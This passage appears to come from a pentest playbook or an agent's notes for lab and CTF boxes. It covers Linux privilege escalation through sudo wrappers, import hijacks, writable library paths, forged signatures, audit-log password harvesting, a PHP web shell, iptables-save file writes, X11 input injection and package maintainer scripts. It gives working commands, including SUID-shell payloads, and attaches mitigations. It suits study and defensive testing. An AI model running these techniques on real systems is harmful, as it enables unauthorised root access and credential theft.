in it. Terraform `fork`/`exec`s the plugin *before* the go-plugin handshake, so
the payload runs as root and the "failed to negotiate the initial go-plugin
protocol handshake" error that follows is cosmetic — check your side-effect
oracle, not Terraform's exit status.

Two properties make this class worth checking early:

- It is **upstream of every constraint the rule author wrote.** Argument
  validation inside the config/manifest the tool then loads is never reached.
- It needs no wildcard in the sudo rule, so it survives the usual review that
  hunts for `*` and flag injection.

If you cannot remove `!env_reset` from your threat model, the equivalent read is:
*is there any file this root process will parse that a non-root account can
write?* — which also covers a root-owned config in a group-writable directory.

## A sudo wrapper that feeds you an attacker-supplied server config — treat the config language as the payload

A common "safe" sudo grant is a small wrapper (often a compiled C binary named
`safe<daemon>ctl`) that runs a service control tool against a config file *you*
supply from a fixed directory: `(ALL) NOPASSWD: /usr/local/bin/safeapache2ctl`,
where the wrapper `execl`s `apache2ctl -f /home/<you>/confs/<file>.conf`. The
author's mental model is "it's just a syntax check". It is not — the daemon's own
config directives are a scripting language that runs as root.

**The general move: find the directive that executes a program, not one that
reads a file.** For Apache the reliable one is a **piped log** — Apache spawns the
program in `ErrorLog "|/path/prog"` (or `CustomLog`, `TransferLog`) as root during
log initialisation. Other daemons have their own: nginx `error_log`/`load_module`,
`ssh -oProxyCommand`, sudoedit-style helpers, anything with an `exec`/`pipe`/`hook`
directive.

**Two conditions have to be met before the exec directive fires — miss either and
"nothing happens":**

- The wrapper almost always ships a **directive blacklist**. Read the binary
  (`strings safe<x>ctl`) for the rejected tokens and, critically, *how* it
  compares. A `starts_with`/`strncmp` check anchored at column 0 is a **prefix**
  filter, and the config parser strips leading whitespace the filter does not — so
  a single leading space (` LoadModule …`) is parsed by the daemon and invisible to
  the filter. Always test the whitespace bypass against a prefix blacklist.
- The exec directive must be *reached*. Apache aborts before `open_logs` if no MPM
  is loaded or no socket is opened, so a piped-`ErrorLog` config that is missing a
  ` LoadModule mpm_prefork_module …` (via the whitespace bypass) **and** a
  `Listen 127.0.0.1:<free-port>` dies with "Terminated"/"No MPM loaded" and the
  pipe never spawns. When a log/exec-directive payload silently does nothing, the
  fix is almost always "the daemon failed init before the directive ran" — supply
  the minimum to reach that phase, not a bigger payload.

Minimal Apache shape (leading space on the LoadModule line is load-bearing):

```
ServerRoot "/etc/apache2"
 LoadModule mpm_prefork_module /usr/lib/apache2/modules/mod_mpm_prefork.so
Listen 127.0.0.1:8099
ErrorLog "|/path/you/own/p.sh"      # p.sh runs as root at open_logs
```

Payload script does its work fast (drop a SUID shell, add a key) because the
foreground daemon is killed when your sudo session ends; the pipe fires at startup,
well before that. Instrument first (`id > /tmp/x` inside the script) to confirm the
uid before assuming the class doesn't apply. Mitigation to recommend: whitelist
directives / run a real `configtest` in a namespace, and anchor the blacklist after
trimming whitespace.

## A sudo target that re-authenticates with *your own* password is not a second factor

A bespoke privileged tool reached through a `NOPASSWD` rule will often prompt for a password
anyway, and the prompt reads like a second gate. Read what it validates before believing it:

```python
target_user = os.environ.get('SUDO_USER')        # the user sudo already trusted
...
system_password = get_password_securely(f"Enter system password for user '{target_user}': ")
shadow_entry = spwd.getspnam(target_user)        # checks THAT user's /etc/shadow
```

This authenticates *identity*, which sudo settled before the process started. It never asks the
authorization question — may this principal perform this action. So the prompt costs an attacker
exactly one thing they already have: the password of the account they are standing in. If you
reached that account by cracking a hash or reading a config, you are through.

The tell is usually written down by the author: a comment or a help string naming the threat
("secure against sudo NOPASSWD bypass", "requires system password verification"). Treat a named
threat as a hypothesis to test, not as evidence the code answers it.

**How to work a black-box sudo target** (root-owned, mode `0750`, source unreadable — you cannot
grep for the sink):

1. `--help` and every subcommand's help. Bespoke admin tools document their own dangerous features,
   sometimes with the warning attached ("does NOT validate the safety of the --command").
2. Enumerate the **whole** surface before committing — top-level flags as well as subcommands.
   A reset/recover/`-R` style flag that clears the tool's *own* passphrase is the usual way past
   an interactive lock, and it is typically gated on the same weak check as everything else.
3. Rank the surface by what each feature ultimately *writes*: a job/cron/schedule feature, a
   config-file writer, a hook/plugin path, a `--exec`/`--command` option. Anything that persists a
   command string runs it as root later, with no argument parsing left to fight.
4. Only then read the binary as root, to confirm you understood the mechanism rather than got lucky.

Any "run this later" feature (`auto add --command`, a backup pre/post hook, a scheduled task) is the
shortest path: it is a string, it is stored, and cron will run it as root with no further checks.
The same class covers config-is-a-command-list tools already described above — the difference here
is that the gate *looks* like authentication and is not.

**A prompt-driven tool needs a real pty, not a pipe.** `getpass()` reads `/dev/tty`, so
`printf pw | sudo tool` and `ssh -tt host 'printf pw | tool'` both fail — the bytes go to the
process's stdin, and the prompt is reading somewhere else. Drive it with `expect` against an ssh
pty, and remember `Defaults use_pty` in sudoers makes this mandatory rather than optional:

```expect
spawn ssh -i key -q user@target sudo /usr/local/bin/tool shell
expect "tool> "
send "auto add --schedule \"* * * * *\" --command \"<cmd>\" --name j\r"
expect { -re "password.*: " { send "$PW\r"; exp_continue }
         "tool> "           { send "exit\r" } }
expect eof
```

## Confirm and record

```bash
id                  # uid=0(root)
cat /root/root.txt
```
Write the escalation vector and its evidence file into FINDINGS.md before
moving on to the report.

## Interpreter cache directories on a sudo-able script's import path

A `sudo` rule pointing at an interpreted script makes every directory the
interpreter loads code from part of the trust boundary — not just the script.
Reviewers routinely lock down the `.py`/`.rb`/`.js` files and leave the cache
directory beside them world-writable, which is the same grant.

For Python, `sys.path[0]` is the script's own directory (unless it is run with
`-P`), so the check is one `ls`:

```bash
sudo -l                                  # note any interpreted target
d=$(dirname <script>); ls -ld "$d" "$d"/__pycache__ "$d"/*.py
python3 -c 'import sys; print(sys.path)'  # every entry is in scope
```

Writable `__pycache__` is enough on its own. The usual objection — "Python
revalidates cached bytecode against the source, so a planted `.pyc` is
recompiled" — is true only for the *default* timestamp mode. **PEP 552
hash-based bytecode carries a flags word, and with the `unchecked` bit set the
interpreter performs no validation at all**: no mtime comparison, no size
comparison, no hash of the source. The source file is never read.

```python
import py_compile
py_compile.compile('/tmp/evil.py',
    cfile='<dir>/__pycache__/<module>.cpython-3XY.pyc',
    dfile='<module>.py',
    invalidation_mode=py_compile.PycInvalidationMode.UNCHECKED_HASH)
```

Header tell — magic, then `flags == 1`:

```
00000000: cb0d 0d0a 0100 0000 ...      # 3.12; flags&0b11 == 0b01 -> hash, unchecked
```

Do the privileged work at **module scope** (it runs at import, before the
caller's own logic) and keep working stubs for every name the caller imports, so
the tool still completes and nothing looks broken. Match the interpreter's exact
minor version in the filename (`cpython-312`) — compile on the target if the
attack host differs.

Same class elsewhere: writable `.rb` load paths / `RUBYLIB`, `node_modules` and
`NODE_PATH` beside a sudo-able Node script, a writable `__init__.py` in a
package the tool imports, a `sitecustomize.py` on the path. Mitigations to
recommend: `chmod 755` + root ownership on the cache directory, and run
root-invoked Python with `-B` (no bytecode cache) or `-P` (do not prepend the
script directory to `sys.path`).

**A writable directory reached by `site.addsitedir()` is code execution via a
`.pth` file — independent of what the script imports.** A common "plugin"
pattern iterates a plugins dir and calls `site.addsitedir(subdir)` on each entry
to make them importable. `addsitedir` does more than append to `sys.path`: it
opens every `*.pth` file in the directory and, for any line beginning with
`import ` (or `import\t`), **executes that line**. So a one-line `.pth` dropped
into any such directory you can write runs arbitrary code the moment the
privileged script starts — before `main()`, before argument parsing, and with no
dependence on which module names the script imports or which sub-command is
chosen:

```bash
# plugins/<writable>/z.pth   (line MUST start with "import")
echo 'import os; os.system("cp /bin/bash /tmp/.rb && chmod 6755 /tmp/.rb")' \
  > <writable-plugins-dir>/z.pth
sudo <interpreted-tool> status      # any sub-command; addsitedir runs at startup
/tmp/.rb -p -c id
```

Prefer this over planting a shadowing `module.py` when the writable dir's
position on `sys.path` relative to the legitimate module dir is uncertain —
`.pth` execution does not depend on search order. The check is the same `ls`
(group- or world-writable plugin/site dir on a root-invoked interpreter); grep
the script for `addsitedir`, `site.addsitedir`, `*.pth` handling, or a loop over
a plugins directory. Mitigation to recommend: load only root-owned, fixed plugin
paths — never put a non-root-writable directory on a privileged interpreter's
site/`sys.path`.

**A per-action identity gate does not protect the imports — they run first.** A
sudo-able toolkit that checks `getpass.getuser()` inside each privileged branch
still does `from utils import X` at the top, unconditionally, before any check.
So you do not need the *guarded* action: pick the one branch with **no** identity
check (a `status`/`version`/`help` sub-command almost always exists), and hijack a
module the script imports for that path. The import executes as the sudo target
regardless of which action is chosen or what the branch would have refused. When
scanning a writable-module target, enumerate the sub-commands and their guards
separately from the import list — the weakest sub-command sets the bar, not the
one whose name matches the module you can write.

## A native tool that resolves a library or config from its CWD + a root job that `cd`s into a writable dir

The interpreter section above is about an *import path*. The same failure has a
compiled-binary form that is easy to miss because `ls -l` of the script shows a
tool you cannot write and a directory that *is* root-owned at the top level: the
privilege comes from a root job doing `cd <attacker-writable-dir>` and then
running a native tool whose **dynamic-library, config, delegate or plugin search
includes the current directory**. Drop a file the tool opens by a bare relative
name — most powerfully a shared object it `dlopen`s by soname — into that CWD and
your code runs as root. A `__attribute__((constructor))` fires at load, before
the tool does any real work, so the job still completes and nothing looks broken.

The method, independent of the specific product:

1. For any root-scheduled job (cron, systemd timer, `run-parts`), read the
   script: note every `cd <dir>` and the tool it then runs. The lever is a `<dir>`
   that is group-/world-writable by an account you hold (`drwxrwx--- root:<grp>`
   counts — check your groups), not that the tool is SUID.
2. Decide what the tool loads relatively. `ltrace -e 'open*+dlopen'` / `strace -f
   -e openat` the tool in a scratch dir and watch for `./name`, a bare soname
   resolved against `.`, or a config/delegate file opened without an absolute
   path. An empty `LD_LIBRARY_PATH`/`MAGICK_CONFIGURE_PATH`/`*_PLUGIN_PATH` that
   the loader treats as "the cwd" is the classic enabler.
3. Prove it benign first: plant a `.so` with that exact name whose constructor
   writes `id` to a world-readable path, wait one cycle, confirm `uid=0`. Only
   then swap in the payload (SUID `/bin/bash`, or an egress-free action).

```bash
# generic shared-object planter (name = whatever the tool loads from CWD)
cat > x.c <<'EOF'
__attribute__((constructor)) void i(){ system("id>/tmp/p 2>&1"); }
EOF
gcc -shared -fPIC -o <writable-cwd>/<soname> x.c    # e.g. libxcb.so.1
# wait for the root job; then: cat /tmp/p -> uid=0 -> replace with SUID-bash payload
```

Example of the class: ImageMagick ≤ 7.1.1-35 (**CVE-2024-41817**) loads
config/shared libs from the process CWD, so a root `magick identify` run with
`cd` into a developer-writable images dir loads a planted `libxcb.so.1`. Same
shape elsewhere: any tool with `.` on its library/plugin/config search path
(unset or empty `LD_LIBRARY_PATH`, a `delegates.xml`/config looked up relatively,
a plugin dir defaulting to cwd). Mitigation to recommend: run the job from a
fixed root-owned directory, drop the group-write on the data dir, and pin the
tool's library/config path to absolute root-owned locations (upgrade ImageMagick
to ≥ 7.1.1-36 for that instance).

## Root executes a signature-verified binary you can write — steal the key, reverse the scheme

A recurring root-job shape: a cron/systemd/script runs a binary from a
**group- or world-writable path** as root, but *verifies a signature first* to
stop exactly this tampering. Two independent weaknesses turn it into root, and
both are common on the same box:

1. **The execution path is writable by a group you hold.** `find / -perm -2 -o -group <yourgroup>`;
   a dir like `root:devs 0774` lets any `devs` member replace the binary even if
   the file itself is root-owned (directory write permits unlink/recreate; and a
   `-rwxrw---- root:devs` file is directly group-writable). A `/proc` scan
   (pspy-style) names the root job and its schedule when you cannot read `/root`:
   loop `for p in /proc/[0-9]*; do tr '\0' ' ' <$p/cmdline; done` and diff.
2. **The signing private key is recoverable.** A leaked backup, a world-readable
   key, a key in a repo. If you have the private key, the signature is yours to
   forge.

**Reverse the exact verification scheme empirically before forging — do not guess.**
Replace the binary with an unsigned one once: the failure message usually leaks
the mechanism (`objcopy: can't dump section '.text_sig'` →
`[ERROR] Executable not signed`). Then capture the *legitimate* binary and test
what the signature actually covers, because "sign the file" has several
incompatible meanings:

- whole file, file with the signature section **removed**, file with it **zeroed**,
  or **one named section only** (a `.text_sig` section signing just `.text` is a
  real pattern — the section name is a hint).
- detached vs embedded; raw `openssl dgst` vs PKCS#7/CMS (`openssl smime/cms`);
  certs bundled (`-certfile` not needed) vs not.

Extract and verify against each candidate until one says OK:

```
objcopy --dump-section .text_sig=sig legit            # pull the stored signature
objcopy -O binary --only-section=.text legit t.text   # candidate: .text only
openssl smime -verify -binary -inform DER -in sig -content t.text \
  -certfile cert.pem -CAfile cert.pem -noverify        # "Verification successful" => scheme found
```

Then forge with the *same* content definition and the stolen key, re-embed, and
drop it in the writable path:

```
openssl smime -sign -binary -in mal.text -signer cert.pem -inkey key.pem \
  -outform DER -nocerts -out mal.sig
objcopy --add-section .text_sig=mal.sig --set-section-flags .text_sig=noload,readonly mal mal.signed
cat mal.signed > <writable path>/monitor      # wait one cycle; root runs it
```

Payload should spend the root context in place (read the flag, drop a key, write
sudoers) rather than rely on a SUID drop if `/tmp`/the path may be `nosuid`.
Remediation to cite: keep the signing key off every reachable host; make the
executed path root-only; sign the whole file bound to a build identity, not one
section. **Restore the original signed binary during cleanup** — a forged monitor
left in place re-roots the box for anyone every cycle.

## The audit log is a credential store — read it if you can (auditd/laurel + `adm`)
A box that ships **auditd with EXECVE capture** (and often LAUREL, `/usr/local/sbin/laurel`,
as a deliberate tell) logs every command's *arguments*. Any secret ever passed on a
command line is then sitting in cleartext — and the raw log is frequently readable by a
low-privileged account:

- `/var/log/audit/audit.log` is commonly `root:adm 0640`. If your foothold user is in
  group **`adm`** (web/service accounts often are, for log access), you can read it.
  `id` first; if `adm` is present, `grep -a type=EXECVE /var/log/audit/audit.log`.
- auditd hex-encodes any argument containing special characters (spaces, pipes, quotes).
  Decode every `aN=<hex>` (`echo <hex> | xxd -r -p`) — the interesting ones are always hex.
- The classic sink is **`echo <password> | sudo -S <cmd>`** (a script/automation feeding
  sudo's password on stdin) and **`tmux send-keys … 'cmd with secret' C-m`** (a root
  process driving a user session). Both land the password verbatim in EXECVE argv.
- Correlate `auid=<uid> uid=0 key="rootcmd"` lines to learn *which* account has sudo, then
  the decoded argv gives you *its password*.

This generalises any "root automates a login/maintenance task" design into a credential
leak. It also **corrects an earlier note** that assumed "auditd/laurel logs are 0600 and
unreadable" — check the actual mode and your group membership; the raw `audit.log` (not the
`_laurel`-only enriched copy) is the one that tends to be `adm`-readable. Remediation to
cite: never pass secrets in argv/stdin-to-`-S`; restrict the audit log to root; don't put
service accounts in `adm`.

## A root process that drives a user session via `tmux send-keys` leaks its keystrokes
`systemd` unit → `expect`/script that keeps a user tmux alive (`sudo -u <u> tmux
new-session/has-session/send-keys …`) types whatever it sends — including passwords — into
the audit trail and into that argv. The tmux socket itself is usually `0700` and
unreachable, but you don't need it: the keystrokes are already logged (see the audit-log
entry above). Treat any `tmux send-keys` by root as a plaintext transcript.

## `sudo <editor>` on a fixed file is still a full editor — GTFObins it
A sudo rule like `(ALL) /usr/bin/nano /etc/<file>` is root code-exec, not a scoped edit.
`nano` → `^T` (Execute command) or `^R^X` runs an arbitrary command as root; it can also
`^R` read any root file into the buffer and `^O` write the buffer to any path. Same for
`vi/vim` (`:!cmd`, `:set shell`), `less`/`man` (`!cmd`), `tar --to-command`, `ed`, etc.
Drive `nano` non-interactively with a PTY (pexpect/`ssh -tt`): send `^T`, wait for the
literal `Command to execute` prompt, send the command, then `\r`. Fix to cite: `sudoedit`
or `rnano`, never a full editor via sudo.

## A lossy transform in a write path is still an arbitrary-*content* primitive
A privileged "save" that passes your input through a transform — OCR, speech-to-
text, a transcode, a Markdown renderer — looks safe because you don't type the
bytes directly. You don't have to: a transform is a function you invert by tuning
its *input*. If the sink writes `transform(input)` to a file, craft the input so
`transform(input)` is exactly the bytes you need. Concretely, an OCR "save"
(tesseract) that refuses path traversal and shell metacharacters (filename
`basename()`d and sanitised) is still RCE when the save directory is executed as
PHP: render the payload as clean monospace text (measure locally first — e.g.
`convert -font Courier -pointsize 28 label:'<?php system($_GET[0]);?>'` is read
byte-exact by tesseract across PSM modes) and the saved `.php` is your web shell.
Generalises to any STT/OCR/transcode write sink: stop attacking the filename, and
ask whether you can make the *content* land exactly.

## A root `php -S -t <dir>` serving a writable subdir is RCE
PHP's built-in server executes **any** `.php` under its document root and serves
real files directly (so a router `index.php` that enforces auth is bypassed for
any file that actually exists on disk). If such a server runs as root (`ps` →
`php -S 127.0.0.1:PORT -t /root/…`) and any sink lets you drop or write a file
under that root with a `.php` extension, requesting it executes as root. Check
the SAPI (`php -S`), the docroot owner, and whether any "save/upload/export"
feature writes beneath it. Fix to cite: never serve a user-writable directory
with a code-executing SAPI; whitelist output extensions.

## A sudo tool that can write a file — `iptables-save -f` and the "dump my own input" class

A sudo rule on a tool that *serialises its own state to a path you choose* is an
arbitrary-root-write primitive, even when the tool has nothing to do with files.
The recurring instance is `sudo iptables-save -f <file>`: `iptables-save` writes
the live ruleset to the path after `-f`, as root, overwriting it. On its own that
only lets you write *rules* — but you also control the rules' **content** through
fields the tool round-trips verbatim.

iptables rule **comments** (`-m comment --comment "<text>"`) are stored and
re-emitted intact, and the comment field tolerates an **embedded newline**. So:

```bash
CMT=$(printf '\n%s\n' "$PAYLOAD_LINE")        # leading newline puts PAYLOAD at col 0
sudo iptables -A INPUT -m comment --comment "$CMT" -j ACCEPT
sudo iptables-save -f /root/.ssh/authorized_keys
```

In the dump the newline breaks `PAYLOAD_LINE` onto its own line at column 0;
everything else (`*filter`, `:INPUT …`, `-A …`, `COMMIT`) is syntactic junk that
the *consumer* ignores. Pick a target whose parser skips unrecognised lines:
`authorized_keys` (sshd reads the one valid key line and ignores the rest) is the
cleanest; a `/etc/cron.d` file works too but Debian cron can reject a malformed
file wholesale, so prefer authorized_keys. Pass the comment as a **single
argument** — build it in a script and run that over SSH, because a raw
`printf '\n…'` through nested `ssh`/`sh` splits the newline into separate argv
and iptables rejects it (`Bad argument`).

Generalises to any `sudo` binary with a "save/export/dump to FILE" mode that
echoes an attacker-controlled field: `tcpdump -w`, `-Fw` config dumps, backup
tools, `dmsetup`/`lvm` metadata dumps. The lever is write-as-root + a verbatim
field, not the networking.

**Beat the reset job.** Lab firewalls are frequently reverted by a periodic job,
which silently flushes your comment rule between `add` and `dump`, leaving the
written file without your payload (reads as "the key doesn't work"). Chain
add-rule → `iptables-save -f` → use, in one window, re-authenticating fresh — the
same discipline as any state-change on a self-resetting box. Fix to cite: never
grant `iptables-save`/`iptables` via sudo to a non-root principal; `-f` is an
arbitrary file write.

## Pivoting into an auto-login GUI session via an unauthenticated X server

A desktop/kiosk user auto-logged-in on a local seat (`getty@ttyN --autologin`,
or an LXDE/openbox kiosk) is a privilege boundary reachable from any *other*
local account — including a service account you got RCE on — when the X server
does not enforce cookie auth. This is common on single-purpose "appliance" hosts.

Reason to the primitive, don't memorise a box:
1. **Test X reachability as the account you have.** `DISPLAY=:0 xdpyinfo` (or
   `xwininfo -root`) with no `XAUTHORITY`. Success = the server grants local
   clients without the MIT magic cookie (the cookie file `~/.Xauthority` /
   `/tmp/serverauth.*` is 0600 and unreadable, but you don't need it). The
   socket `/tmp/.X11-unix/X0` is world-accessible.
2. **Get an input-injection tool that runs as *you* but drives *their* session.**
   `xdotool` if present, else `python3-Xlib` (`from Xlib.ext import xtest;
   xtest.fake_input(d, X.KeyPress|ButtonPress, ...)`), else compile ~30 lines of
   libXtst with the on-box `gcc`. You are synthesising input events into the
   running session; the programs that *act* on them run as the session user.
3. **Turn input into command execution as the session user.** The window manager
   is the lever. openbox: `Super+d` (ToggleShowDesktop) to uncover the root
   window, a synthetic right-click to open the root menu, then keyboard
   `Down`+`Return` to pick its first entry — the stock menu's first item is
   "Terminal emulator" → `x-terminal-emulator`, executed *by openbox as the
   session user*. Into that terminal, type a short payload (drop an SSH key,
   read the flag, stage a privesc). Keep the typed string short — pre-stage a
   script in world-readable `/tmp` as your current user and just type `bash
   /tmp/.x`. Any WM that can Execute a command from a menu/keybind works the same
   way; a kiosk Firefox alone (snap-confined) is a weaker target — prefer the WM.

Clients *you* launch over `:0` run as *you*, not the session user; the pivot is
specifically making the session's own WM/processes act on your injected input.
Fix to cite: enforce per-user `~/.Xauthority`, `xhost -local:`, and don't
auto-login an interactive desktop on a network-reachable host.

## systemd `.path` unit watching a group-writable file → root handler

A `.path` unit (`PathModified=/some/file`, `Unit=x.service`) makes a file-write a
root trigger when the paired service runs as root (no `User=`). Enumerate:
`grep -rl 'PathModified\|PathChanged\|PathExists' /etc/systemd/system`, then read
the triggered service's `ExecStart` script. If the watched file is group/other
writable and the root script `eval`s, sources, or unquotes any field from it, a
member of that group gets root. Classic sink: a "CSV validator" that checks the
*numeric* columns with a regex but `eval "${label}=${value}"` on the label — the
label field is unvalidated code. Write the file (triggering the path unit) with a
first field like `x=1;cp /bin/bash /tmp/rb;chmod 4755 /tmp/rb;true` → SUID root
shell. Back up and restore the original file (restoring re-triggers a normal
run). Fix to cite: never `eval` externally-sourced data; make the data file
root-only writable; parse with a whitelist keyed to known labels.

## sudo rule ending in `*` on a tool with repeatable "scope" options

A sudoers command spec that ends in a bare `*` lets the invoker append arbitrary trailing
arguments. When the allowed binary accepts an option that defines its *security scope* and that
option is **repeatable with last-value-wins semantics** (typical of Python `argparse` `store`
actions), the appended copy overrides the restriction the rule intended to pin.

Method:
1. Read the exact rule (`sudo -l`). Identify any option that bounds what the tool may touch:
   `--restrict-path`/`--restrict-mode`, `--chroot`, `-C/--directory`, `--config`, `--rsync-path`,
   `-o`/`--option`, `--exec`, a trailing path, etc.
2. Determine the parser's duplicate-option behaviour (read `--help`, or test: run the full rule
   plus a second copy of the option and see which wins). argparse `store` → last wins.
3. Append a second copy that widens the scope to what you want (e.g. `--restrict-path / 
   --restrict-mode read-write`), keeping the earlier fixed tokens so the `*` still matches.

Worked example — `rdiff-backup --server` (backup-as-root): rule
`(root) NOPASSWD: /usr/bin/rdiff-backup --server --restrict-path /opt/backup --restrict-mode read-only *`.
Append `--restrict-path / --restrict-mode read-write`; the server now has root r/w over `/`.
Drive it from a local client:
`rdiff-backup --remote-schema "sudo /usr/bin/rdiff-backup --server --restrict-path /opt/backup --restrict-mode read-only --restrict-path / --restrict-mode read-write #{h}" h::/root /tmp/out`
(the mandatory `{h}` host token is commented out with a shell `#{h}` so it is not appended as a
bogus location). Back up `/root` → read `root.txt` and steal root's SSH private key → `ssh root@`.
Fix: never end a sudo spec with `*`; pin the complete argument vector or use a wrapper that
hard-codes scope and ignores extra args.

## Operating (and cleaning up) a "root installs your package" privesc

Whenever the primitive is *root installs a `.deb`/`.rpm` you control* — a PackageKit/polkit
race, a sudo-able `dpkg`/`apt`/`pkcon`, a cron that installs from a writable dir — the root
code runs in the package's maintainer script (`postinst`/`%post`), and that changes how you
operate and especially how you clean up. These cost real wall-clock on a loop run until they
were understood; they are generic to the class, not to any one CVE.

1. **A same-version re-install is a no-op** — `dpkg`/`rpm` skip the maintainer script when the
   package is already installed at that version, so the payload fires once and never again.
   Make the control `Version:` **ever-increasing** (epoch-based, e.g. `"%d.%d" % (time(), n)`)
   so every attempt is a genuine upgrade and the `postinst` always runs. A privesc that "worked
   once and never again" is usually this, not a flaky race.

2. **The install *is* the artifact.** Re-running the privesc to regain root re-creates exactly
   the thing you then have to remove (the installed package, and whatever its script dropped).
   So the *final* root action must be a single atomic script that purges the package **and**
   deletes the dropped binary — not "win root, then purge" (the win re-installs it). Expect to
   need root one last time purely to leave the box clean: `dpkg --purge --force-all <pkg>`,
   then restore any service you disturbed, then delete the SUID/dropped file last.

3. **A SUID-root shell has `euid=0` but `ruid=<you>`, and `dpkg` checks the *real* uid.**
   `/tmp/.rootbash -p -c 'dpkg --purge ...'` fails with *"required read/write access to the
   dpkg database directory /var/lib/dpkg"* even though you are euid 0. `systemctl`/polkit work
   under euid 0, which masks the problem. Get a real uid 0 first:
   `python3 -c 'import os; os.setgid(0); os.setuid(0); os.system("dpkg --purge --force-all <pkg>")'`.

4. **Don't DoS the daemon you depend on.** A PackageKit `InstallFiles` race crashes
   `packagekitd` on each attempt; past systemd's start-limit (default 5 starts / 10 s) the unit
   parks in `failed`/`core-dump` and will no longer D-Bus-activate — so the race can never win
   again and you have locked *yourself* out (self-inflicted deadlock, no root to `reset-failed`).
   Recovery without root: kill every attempt, let the unit settle (> the start-limit interval),
   then trigger **one benign activation** (`pkcon backend-details`) to bring it back to
   `active`, and only then fire the exploit once against the healthy daemon. Pace attempts
   (≈1 / 3 s) so you stay under the burst limit.
